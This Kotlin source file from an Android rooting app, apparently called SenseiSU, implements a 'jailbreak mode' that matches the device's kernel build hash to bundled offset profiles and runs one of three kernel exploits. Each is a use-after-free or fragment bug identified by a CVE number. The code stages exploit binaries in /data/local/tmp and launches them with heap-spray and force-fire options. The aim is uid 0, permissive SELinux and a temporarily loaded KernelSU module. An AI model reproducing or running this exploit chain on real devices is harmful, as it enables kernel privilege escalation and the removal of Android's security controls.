package com.senseisu.ssu.ui.sensei

import android.content.Context
import com.topjohnwu.superuser.Shell
import java.io.File

/**
 * 越狱模式的环境探测与载荷执行。
 *
 * 事实边界（照实写清楚，避免误判）：
 *  · 载荷只认「内核 build 精确匹配」的配置档。uname -r 里的 -g<hash> 就是那一把钥匙，
 *    对不上就没有配置档，硬注入等于往错误地址写内核内存。
 *  · tool 自己会做 KASLR 泄漏、UAF、写原语、SELinux 窗口，本层只负责把文件和参数摆对。
 *  · 提权成功后由 late-load.sh 接手装载临时 KernelSU 模块，重启即失效。
 */
object Jailbreak {

    /** 与上游一致的落盘目录 */
    const val WORK_DIR = "/data/local/tmp/cve99491"

    /** real_cred 模式：保持 cred == real_cred，避免后续内核一致性校验发现不一致 */
    const val MODE = "real_cred"

    /** 载荷在 assets 里的根 */
    private const val ASSET_ROOT = "jailbreak"

    data class Env(
        val kernelRelease: String,
        val buildHash: String?,
        val profileFound: Boolean,
        val profileLabel: String,
        /** 内置配置档总数，用来告诉用户这套载荷覆盖了多少内核 build */
        val profileCount: Int,
        val uhidUsable: Boolean,
        val selinuxEnforcing: Boolean,
        val hasRoot: Boolean,
        val managerPackage: String,
        /** 命中的机型代号，如 PJZ110；未识别为 null */
        val deviceCode: String?,
        /** 机型中文名，如「一加 13」 */
        val deviceName: String?,
        /** 该 build 是否经真机验证 */
        val buildVerified: Boolean,
        /** 配置档库覆盖的内核版本列表（去重排序） */
        val coveredKernels: List<String>,
        /** 当前可用的提权通道 */
        val channel: PrivilegeChannel.Kind,
        /** Stellar 服务端是否已安装（用于给出更准确的引导） */
        val stellarInstalled: Boolean,
        /** 命中的漏洞；null 表示都不支持 */
        val cve: String?,
    )

    // ── 探测 ─────────────────────────────────────────────

    /** 从 uname -r 里抠出 -g<hash> 段，例如
     *  `6.6.118-android15-8-g9bc34d5b0c79-abogki537459655-4k` → `9bc34d5b0c79` */
    fun buildHashOf(release: String): String? =
        Regex("-g([0-9a-f]{8,16})").find(release)?.groupValues?.getOrNull(1)

    fun probe(ctx: Context): Env {
        val release = runCatching {
            Shell.cmd("uname -r").exec().out.firstOrNull()?.trim().orEmpty()
        }.getOrDefault("")

        val hash = buildHashOf(release)
        val profile = hash?.let { "$ASSET_ROOT/profiles/g$it.json" }
        val wacomOk = profile != null && assetExists(ctx, profile)
        val timerOk = hasTimerConf(ctx, release)
        // 43284 覆盖面最广（5.10~6.18），但需要 JNI 库和匹配的 LKM，
        // 而且必须在特权域里跑，所以排在两条内置链之后。
        val fragOk = wacomOk.not() && timerOk.not() &&
            runCatching { DirtyFrag.available(ctx) }.getOrDefault(false)
        val hitCve = when {
            wacomOk -> "CVE-2026-99491"
            timerOk -> "CVE-2026-98260"
            fragOk -> "CVE-2026-43284"
            else -> null
        }
        val found = hitCve != null
        val label = if (wacomOk) hash.orEmpty() else ""

        val uhid = File("/dev/uhid").let { it.exists() && it.canRead() }

        val enforcing = runCatching {
            Shell.cmd("getenforce").exec().out.firstOrNull()?.trim()
                ?.equals("Enforcing", ignoreCase = true) == true
        }.getOrDefault(true)

        // 注意：hasRoot 只表示「本进程拿到 su」，真正的可用通道由 PrivilegeChannel 判定
        val hasRoot = runCatching { Shell.isAppGrantedRoot() == true }.getOrDefault(false)

        val profileCount = runCatching {
            ctx.assets.list("$ASSET_ROOT/profiles")?.size ?: 0
        }.getOrDefault(0)

        val channel = runCatching { PrivilegeChannel.detect() }
            .getOrElse { PrivilegeChannel.Status(PrivilegeChannel.Kind.NONE, false, false, false, -1) }

        // 设备索引：143 个配置档 + 机型对照，用于把「内核 build」翻译成「你的机子叫什么」
        val index = loadIndex(ctx)
        val hit = index.profiles.firstOrNull { it.hash == hash }
        val code = hit?.devices?.firstOrNull()
        val name = code?.let { index.devices[it]?.name }
        val kernels = index.profiles.map { it.kernel }.filter { it.isNotBlank() }
            .distinct().sortedBy { k -> k.split('.').mapNotNull { it.toIntOrNull() }
                .let { v -> v.getOrElse(0) { 0 } * 10000 + v.getOrElse(1) { 0 } * 100 + v.getOrElse(2) { 0 } } }

        return Env(
            kernelRelease = release.ifBlank { "未知" },
            buildHash = hash,
            profileFound = found,
            profileLabel = label,
            profileCount = profileCount,
            uhidUsable = uhid,
            selinuxEnforcing = enforcing,
            hasRoot = hasRoot,
            managerPackage = ctx.packageName,
            deviceCode = code,
            deviceName = name,
            buildVerified = hit?.verified == true,
            coveredKernels = kernels,
            channel = channel.kind,
            stellarInstalled = channel.stellarInstalled,
            cve = hitCve,
        )
    }

    data class DeviceMeta(val name: String, val status: String)
    data class ProfileMeta(
        val hash: String,
        val kernel: String,
        val devices: List<String>,
        val verified: Boolean,
    )
    data class Index(
        val devices: Map<String, DeviceMeta>,
        val profiles: List<ProfileMeta>,
    )

    @Volatile
    private var cachedIndex: Index? = null

    /** 读取内置设备索引；解析失败时返回空索引，页面据此退化成「未识别」。 */
    fun loadIndex(ctx: Context): Index {
        cachedIndex?.let { return it }
        val parsed = runCatching {
            val text = ctx.assets.open("$ASSET_ROOT/device-index.json")
                .bufferedReader().use { it.readText() }
            val root = org.json.JSONObject(text)

            val devObj = root.optJSONObject("devices")
            val devices = mutableMapOf<String, DeviceMeta>()
            devObj?.keys()?.forEach { k ->
                val o = devObj.optJSONObject(k) ?: return@forEach
                devices[k] = DeviceMeta(
                    name = o.optString("name"),
                    status = o.optString("status"),
                )
            }

            val arr = root.optJSONArray("profiles")
            val profiles = mutableListOf<ProfileMeta>()
            if (arr != null) {
                for (i in 0 until arr.length()) {
                    val o = arr.optJSONObject(i) ?: continue
                    val codes = mutableListOf<String>()
                    o.optJSONArray("devices")?.let { a ->
                        for (j in 0 until a.length()) codes += a.optString(j)
                    }
                    profiles += ProfileMeta(
                        hash = o.optString("hash"),
                        kernel = o.optString("kernel"),
                        devices = codes,
                        verified = o.optBoolean("verified"),
                    )
                }
            }
            Index(devices, profiles)
        }.getOrElse { Index(emptyMap(), emptyList()) }

        cachedIndex = parsed
        return parsed
    }

    private fun assetExists(ctx: Context, path: String): Boolean =
        runCatching { ctx.assets.open(path).close() }.isSuccess

    // ── CVE-2026-98260（POSIX timer UAF，覆盖 5.7~6.1.190）──

    /** 98260 的 conf 是按完整 uname -r 命名的，必须逐字匹配 */
    fun findTimerConf(ctx: Context, release: String): String? = runCatching {
        // 用户导入的优先（自己的档可能比内置的新）
        val (local, assetName) = ProfileStore.resolveTimerConf(ctx, release)
        if (local != null) return local.name
        assetName ?: ctx.assets.list("$ASSET_ROOT/cve98260/conf")
            ?.firstOrNull { it.removeSuffix(".conf") == release }
    }.getOrNull()

    fun hasTimerConf(ctx: Context, release: String): Boolean = findTimerConf(ctx, release) != null

    /**
     * 走 98260 提权。
     *
     * timer 在拿到 uid 0 之后会 exec 硬编码路径 `/data/local/tmp/ksu_stage.sh`，
     * 所以交接脚本必须落在那个位置，不能放子目录。
     */
    fun runTimer(ctx: Context, onLog: (String) -> Unit): Int {
        val release = runCatching {
            Shell.cmd("uname -r").exec().out.firstOrNull()?.trim().orEmpty()
        }.getOrDefault("")
        val conf = findTimerConf(ctx, release)
        if (conf == null) {
            onLog("[fail] 没有与 $release 匹配的 conf")
            return -1
        }

        val stage = File(ctx.filesDir, "jb-timer").apply { mkdirs() }
        val timerFile = File(stage, "timer")
        val stageSh = File(stage, "ksu_stage.sh")
        val confFile = File(stage, conf)
        val imported = File(ProfileStore.dir(ctx), conf)
        runCatching {
            copyAsset(ctx, "$ASSET_ROOT/cve98260/timer", timerFile)
            copyAsset(ctx, "$ASSET_ROOT/cve98260/ksu_stage.sh", stageSh)
            if (imported.isFile) {
                imported.copyTo(confFile, overwrite = true)
                onLog("使用导入的配置档：$conf")
            } else {
                copyAsset(ctx, "$ASSET_ROOT/cve98260/conf/$conf", confFile)
            }
        }.onFailure {
            onLog("[fail] 载荷释放失败：${it.message}")
            return -1
        }

        val w = "/data/local/tmp/cve98260"
        val s = shellQuote(stage.absolutePath)
        val kmi = kmiOf(release)
        val script = buildString {
            append("mkdir -p '$w' || exit 1")
            append("; rm -f '$w/timer' '$w/$conf' 2>/dev/null")
            append(" && cp $s/timer '$w/timer'")
            append(" && cp $s/${conf} '$w/$conf'")
            // 交接脚本必须放在 timer 硬编码的路径上
            append(" && cp $s/ksu_stage.sh /data/local/tmp/ksu_stage.sh")
            append(" && chmod 755 '$w/timer' /data/local/tmp/ksu_stage.sh")
            append(" && cd '$w'")
            append(" && MGR_PKG=${shellQuote(ctx.packageName)}")
            if (kmi.isNotBlank()) append(" KSU_KMI=${shellQuote(kmi)}")
            append(" ./timer --conf '$w/$conf' shell")
            append("; rc=\$?; echo \"[done] timer rc=\$rc\"")
            append("; mkdir -p /sdcard/Download/SenseiSU 2>/dev/null")
            append("; cp /data/local/tmp/cve98260/stage.txt /sdcard/Download/SenseiSU/jailbreak-98260.txt 2>/dev/null")
            append("; exit \$rc")
        }

        onLog("载荷: CVE-2026-98260")
        onLog("内核: $release")
        onLog("配置: $conf")
        return PrivilegeChannel.execShell(script, onLog)
    }

    /** 从 release 推 KMI，如 6.6.118-android15-8-... → android15-6.6 */
    fun kmiOf(release: String): String {
        val m = Regex("(\\d+)\\.(\\d+)\\.\\d+-android(\\d+)").find(release) ?: return ""
        val major = m.groupValues[1]
        val minor = m.groupValues[2]
        val api = m.groupValues[3]
        return "android$api-$major.$minor"
    }

    // ── 执行 ─────────────────────────────────────────────

    /**
     * 释放载荷并调用 tool。
     *
     * @return tool 的退出码；-1 表示前置阶段就失败了。
     */
    fun run(ctx: Context, onLog: (String) -> Unit): Int {
        val env = probe(ctx)
        if (!env.profileFound || env.buildHash == null) {
            onLog("[fail] 当前内核没有内置配置档，拒绝执行")
            onLog("       uname -r = ${env.kernelRelease}")
            onLog("       需要配套标定（boot.img → kallsyms/BTF → 106 键偏移）才能安全注入")
            return -1
        }

        // 载荷必须先落到应用私有目录：assets 里的文件不可执行，
        // 且 /data/local/tmp 的拷贝要做一次原子替换，避免上次残留导致 ETXTBSY。
        val stage = File(ctx.filesDir, "jb-stage").apply { mkdirs() }
        val profileName = "profile.json"
        val toolFile = File(stage, "tool")
        val profileFile = File(stage, profileName)
        val lateFile = File(stage, "late-load.sh")

        runCatching {
            copyAsset(ctx, "$ASSET_ROOT/tool", toolFile)
            copyAsset(ctx, "$ASSET_ROOT/profiles/g${env.buildHash}.json", profileFile)
            copyAsset(ctx, "$ASSET_ROOT/late-load.sh", lateFile)
        }.onFailure {
            onLog("[fail] 载荷释放失败：${it.message}")
            return -1
        }

        val w = shellQuote(WORK_DIR)
        val s = shellQuote(stage.absolutePath)
        val mgr = shellQuote(env.managerPackage)

        // 顺序照上游纪律来：
        //  1) 先 unlink 旧的 tool（上次失败的 holder 可能还映射着它，cp 会 ETXTBSY）
        //  2) 全部用 && 串起来，任何一步失败立即中止，不带旧载荷往下跑
        //  3) 保留 ./tool 的真实退出码
        val script = buildString {
            append("mkdir -p $w || { echo '[fail] mkdir'; exit 1; }")
            append("; rm -f $w/tool $w/profile.json $w/late-load.sh")
            append("; rm -f /data/local/tmp/ksud.* 2>/dev/null")
            append(" && cp $s/tool $w/tool")
            append(" && cp $s/profile.json $w/profile.json")
            append(" && cp $s/late-load.sh $w/late-load.sh")
            append(" && chmod 755 $w/tool $w/late-load.sh")
            append(" && cd $w")
            append(" && CVE99491_SPRAY_UDP=1 CVE99491_KEEP_PERMISSIVE=1")
            append(" MGR_PKG=$mgr")
            append(" CVE99491_RUNMETA=\"ver=ssu prof=${env.buildHash}\"")
            append(" CVE99491_SHELL_CMD=\"sh $WORK_DIR/late-load.sh\"")
            append(" ./tool --mode=$MODE --force-fire")
            append(" --spray 4096 --spread 512 64")
            append(" --profile ./profile.json")
            append("; rc=\$?; echo \"[done] tool rc=\$rc\"")
            // 日志落一份到用户可见目录，省得每次都要 adb pull
            append("; mkdir -p /sdcard/Download/SenseiSU 2>/dev/null")
            append("; cp $w/tool.log /sdcard/Download/SenseiSU/jailbreak-latest.log 2>/dev/null")
            append("; cp $w/late-load.txt /sdcard/Download/SenseiSU/jailbreak-late-load.txt 2>/dev/null")
            append("; exit \$rc")
        }

        onLog("地址: $WORK_DIR")
        onLog("内核: ${env.kernelRelease}")
        onLog("配置: g${env.buildHash}.json")
        onLog("模式: $MODE")
        onLog("—— tool 输出 ——")

        val out = mutableListOf<String>()
        val err = mutableListOf<String>()
        val code = runCatching {
            Shell.cmd(script).to(out, err).exec().code
        }.getOrElse { e ->
            onLog("[fail] 调起失败：${e.message}")
            return -1
        }

        out.forEach { onLog(it.trimEnd()) }
        err.forEach { onLog("[stderr] ${it.trimEnd()}") }

        return code
    }

    // ── 提权后的自检与收尾 ────────────────────────────────

    /**
     * 越狱是否真的生效。
     *
     * 只看退出码不够严谨：tool 退出 0 也可能只是「载荷跑完但没拿到 uid 0」。
     * 这里直接问系统：当前进程能不能通过通道拿到 uid 0。
     */
    data class Verify(
        val rootUsable: Boolean,
        val uid: Int,
        val selinux: String,
        val kernelModule: Boolean,
    )

    fun verify(onLog: (String) -> Unit): Verify {
        val script = "id -u; getenforce 2>/dev/null; " +
            "grep -c '^kernelsu' /proc/modules 2>/dev/null || echo 0"
        val out = mutableListOf<String>()
        val err = mutableListOf<String>()
        runCatching {
            when (PrivilegeChannel.detect().kind) {
                PrivilegeChannel.Kind.ROOT ->
                    Shell.cmd(script).to(out, err).exec()
                PrivilegeChannel.Kind.STELLAR -> {
                    val p = roro.stellar.Stellar.newProcess(arrayOf("sh", "-c", script), null, null)
                    p.inputStream.bufferedReader().forEachLine { out += it }
                    p.waitFor()
                }
                PrivilegeChannel.Kind.NONE -> Unit
            }
        }

        val uid = out.getOrNull(0)?.trim()?.toIntOrNull() ?: -1
        val selinux = out.getOrNull(1)?.trim().orEmpty().ifBlank { "?" }
        val mod = (out.getOrNull(2)?.trim()?.toIntOrNull() ?: 0) > 0

        onLog("[verify] uid=$uid selinux=$selinux kernelsu_module=$mod")
        return Verify(uid == 0, uid, selinux, mod)
    }

    /**
     * 越狱结束后的软重启：内核内存清空，临时 root 自动消失，
     * 设备回到未越狱状态。比让用户手动长按电源更安全。
     */
    fun softReboot(onLog: (String) -> Unit) {
        onLog("正在重启界面以恢复原状…")
        runCatching { ShellUtilsShim.fastCmd("setprop ctl.restart zygote") }
    }

    /** 避免直接依赖 ShellUtils 的具体类，统一从这里走 */
    private object ShellUtilsShim {
        fun fastCmd(cmd: String): String = com.topjohnwu.superuser.ShellUtils.fastCmd(cmd)
    }

    private fun copyAsset(ctx: Context, assetPath: String, dest: File) {
        ctx.assets.open(assetPath).use { input ->
            dest.outputStream().use { output -> input.copyTo(output) }
        }
        dest.setExecutable(true, false)
        dest.setReadable(true, false)
    }

    private fun shellQuote(v: String): String = "'" + v.replace("'", "'\\''") + "'"
}
